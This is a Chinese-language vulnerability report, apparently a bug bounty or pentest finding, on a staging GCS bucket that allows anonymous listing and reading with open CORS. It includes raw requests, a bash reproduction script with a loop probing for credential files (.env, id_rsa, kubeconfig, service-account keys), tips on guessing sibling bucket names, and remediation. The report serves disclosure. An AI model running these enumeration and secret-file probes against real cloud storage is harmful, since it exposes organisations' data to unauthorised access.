# GCS staging CDN 桶 <bucket>：匿名 ListBucket + GetObject + CORS Origin:*

## 结论
`https://storage.googleapis.com/<bucket>/`（本例 `<brand>-staging-cdn`）桶 ACL 对 `allUsers`
同时授予 `storage.objects.list` 与 `storage.objects.get`：
- 零凭据 GET `/?prefix=&max-keys=1000` → `HTTP/2 200` + `application/xml` + `<ListBucketResult>`，
  单页即穷尽全部对象键（本例 518 个，`IsTruncated=false`），无需 marker 翻页；
- 键名拿到后直接 GET 即返原文，无需签名 URL；
- 桶 CORS 为 `Origin: *` + `Method: GET`，带任意 `Origin` 头取对象回
  `access-control-allow-origin: *` → 任意外部网页可跨源读取；
- 桶级 `?acl` → `403 storage.buckets.getIamPolicy`，暴露面仅 list+get 两项；
- 未发现 `.env`/`.git/config`/service-account/kubeconfig/tfstate/backup/*.js.map/id_rsa 类敏感对象
  （36 条逐条探测全 404 `NoSuchKey`），实际内容为国旗/赛事图标/官网配图 + 2 个残留 PHP 辅助脚本源码。

## 桶名发现路径（本例）
地区站前端内联 config 与页面 HTML 里出现
`https://storage.googleapis.com/<brand>-staging-cdn/country-flags/svg-src/<cc>.svg`
（另见 `country-flags/countries.json`），据此反解出 staging 环境桶名。
同品牌通常并存 `<brand>-cdn` / `<brand>-dev` / `<brand>-<region>-cdn` / `<brand>-staging-cdn`，逐个子域/桶名试。

## 原始请求 / 响应

### 1) 一发定性（XML API 匿名列举）
```
GET /<bucket>/?prefix=&max-keys=1000 HTTP/2
Host: storage.googleapis.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36
Accept: */*
```
```
HTTP/2 200
content-type: application/xml
content-length: 140465

<?xml version='1.0' encoding='UTF-8'?>
<ListBucketResult xmlns='http://doc.s3.amazonaws.com/2006-03-01'>
  <Name><bucket></Name><Prefix></Prefix><Marker></Marker>
  <MaxKeys>1000</MaxKeys><IsTruncated>false</IsTruncated>
  <Contents><Key>country-flags/countries.json</Key><Size>8125</Size>
    <Generation>1600978604518393</Generation><MetaGeneration>1</MetaGeneration>...</Contents>
  ...（共 518 条 <Contents>）
</ListBucketResult>
```
键数自校验：`grep -o '<Key>[^<]*</Key>' list1.xml | wc -l` → `518`。
`Generation` / `MetaGeneration` 是 GCS XML API 特有字段 → 后端确为 Google Cloud Storage。

### 2) JSON API 交叉验证（排除单一路径偶发）
```
GET /storage/v1/b/<bucket>/o?maxResults=1000 HTTP/2
Host: storage.googleapis.com
```
```
HTTP/2 200
content-length: 538188

{"kind":"storage#objects","items":[ ... 518 个 storage#object ... ]}
```
无 `nextPageToken` → 对象总数确为 518，与 XML API 一致。

### 3) 匿名 GetObject + CORS 判据
```
GET /<bucket>/country-flags/countries.json HTTP/2
Host: storage.googleapis.com
Origin: https://evil.example
```
```
HTTP/2 200
access-control-allow-origin: *
access-control-expose-headers: X-GUploader-UploadID,X-Google-Trace,...
x-goog-generation: 1600978604518393
x-goog-stored-content-length: 8125
```

### 4) 阴性对照（排除泛解析 / 排除请求方式问题）
```
GET /<bucket>/zzq7x9-1794457608-nope.bin HTTP/2
Host: storage.googleapis.com
→ HTTP/2 404  <Error><Code>NoSuchKey</Code>

GET /<brand>-cdn/country-flags/countries.json      → HTTP/2 403 AccessDenied
GET /<brand>-dev/country-flags/countries.json      → HTTP/2 403 AccessDenied
    <Message>Anonymous caller does not have storage.objects.get access ...</Message>
```
同键、同请求方式在兄弟桶上被拒 → 开放与否由各桶自身 ACL 决定。

### 5) 边界探针（只读面确认）
```
GET /<bucket>?acl HTTP/2
Host: storage.googleapis.com
→ HTTP/2 403  <Error><Code>AccessDenied</Code>
   <Details>Anonymous caller does not have storage.buckets.getIamPolicy access ...</Details>
```
同理 `?cors` 可读（本例返回 `<Origin>*</Origin><Method>GET</Method>`），但桶级 IAM 不可读。
本次未执行 PUT/DELETE/ACL 变更。

### 6) 残留源码类对象（影响上限）
```
GET /<bucket>/country-flags/download-country-flags.php
→ 200, 825B, content-type: text/php
  <?php $base_url = "https://flagcdn.com/"; ... copy($src,$dest); ...
  （无硬编码凭据）

GET /<bucket>/sport-icons/rename-icons-to-sport-name.php
→ 200, 389B, 仅 opendir/rename
```

## 复现脚本
```bash
BUCKET='<bucket>'
BASE="https://storage.googleapis.com/$BUCKET"

# 1) 定性
curl -sk --noproxy '*' -o list1.xml -w 'LIST_STATUS=%{http_code} SIZE=%{size_download}\n' \
     "$BASE/?prefix=&max-keys=1000"
grep -o '<Name>[^<]*' list1.xml; grep -o '<IsTruncated>[^<]*' list1.xml
grep -o '<Key>[^<]*</Key>' list1.xml | sed 's/<[^>]*>//g' | sort -u > keys.txt
wc -l keys.txt

# 2) JSON API 交叉验证
curl -sk --noproxy '*' "$BASE" -o /dev/null   # 基线
curl -sk --noproxy '*' "https://storage.googleapis.com/storage/v1/b/$BUCKET/o?maxResults=1000" \
  | python3 -c 'import json,sys;d=json.load(sys.stdin);print("items",len(d.get("items",[])),"next",d.get("nextPageToken"))'

# 3) 目录分布
cut -d/ -f1 keys.txt | sort | uniq -c | sort -rn | head -20

# 4) 匿名 GetObject + CORS
curl -sk --noproxy '*' -D - -o /dev/null -H 'Origin: https://evil.example' \
     "$BASE/$(head -1 keys.txt)" | grep -i 'access-control\|x-goog-stored-content-length'

# 5) 阴性对照
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' "$BASE/zz-$(date +%s)-nope.bin"   # 期望 404

# 6) 敏感键扫（36 条量级，全 404 就收敛定级）
for k in .env .env.production .git/config config.json service-account.json kubeconfig \
         terraform.tfstate backup.zip backup.sql export.sql app.js.map package.json id_rsa server.pem; do
  printf '%-24s %s\n' "$k" "$(curl -sk --noproxy '*' -o /dev/null -w '%{http_code}' "$BASE/$k")"
done

# 7) 边界
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' "$BASE?acl"    # 期望 403
```

## 判据
- `200` + `content-type: application/xml` + `<ListBucketResult><Name>` 为桶名 → 匿名 list 成立。
- 单页 `max-keys=1000` 且 `IsTruncated=false` → 一次即穷尽，键数用 `grep -c '<Key>'` 自校验。
- XML 与 JSON API 的条目数一致、JSON 无 `nextPageToken` → 对象总数可信。
- `GET /<bucket>/<真实 key>` 回 200 且带 `x-goog-generation` → 匿名 get 成立。
- 带 `Origin: https://<evil>` 回 `access-control-allow-origin: *` → 跨源可读（CORS 开放）。
- 随机键 404 `NoSuchKey`、兄弟桶同键 403 `AccessDenied` → 结论不是 catch-all 假阳性。

## 失败时的常见原因
- 根路径 200 但返回 HTML/JSON → 该域是普通 CDN/SPA catch-all，不是桶前端；必须出现 `<ListBucketResult>`。
- `AccessDenied` / `storage.objects.list` → 该桶 list 未开放；改走已知 Key 直读或 `?prefix=` 盲猜。
- 桶名猜错时 GCS 回 `404 NoSuchBucket`（区别于 `NoSuchKey`），可据此区分「桶不存在」与「键不存在」。
- 每页条目少或 `NextMarker` 反复相同 → marker 未 URL 编码（用 `--data-urlencode`）或未回填。
- 该桶 `access-control-allow-origin` 缺失（并非所有开放桶都开 CORS，同主体另一桶即无 ACAO 回显）→ 跨源读取不成立，影响只剩直接下载。
- 有系统代理时先 `--noproxy '*'` 直连复测，代理改写回包会污染 XML 判据。
- 前置 WAF 对 `storage.googleapis.com` 不做拦截，但若走 CDN 子域被 403（点文件/后缀规则），换 `storage.googleapis.com/<bucket>/<key>` 直连即可。

## 影响面
只读、低危：泄露 staging 环境静态资源全清单（518 键）与 2 个开发期残留 PHP 辅助脚本源码（无硬编码凭据），
配合 CORS `*` 可被任意外部页面跨源读取；未触及凭据、用户数据、备份或构建产物。
价值在于键清单本身——它是后续定向探测（配置、备份、sourcemap、私钥）的入口，且 staging 桶常与生产共用发布流程。
修复侧：移除桶 ACL 的 `allUsers` list/get，改签名 URL 或鉴权网关下发；清理开发期脚本与 staging 环境对象；
CORS 收紧到业务域白名单。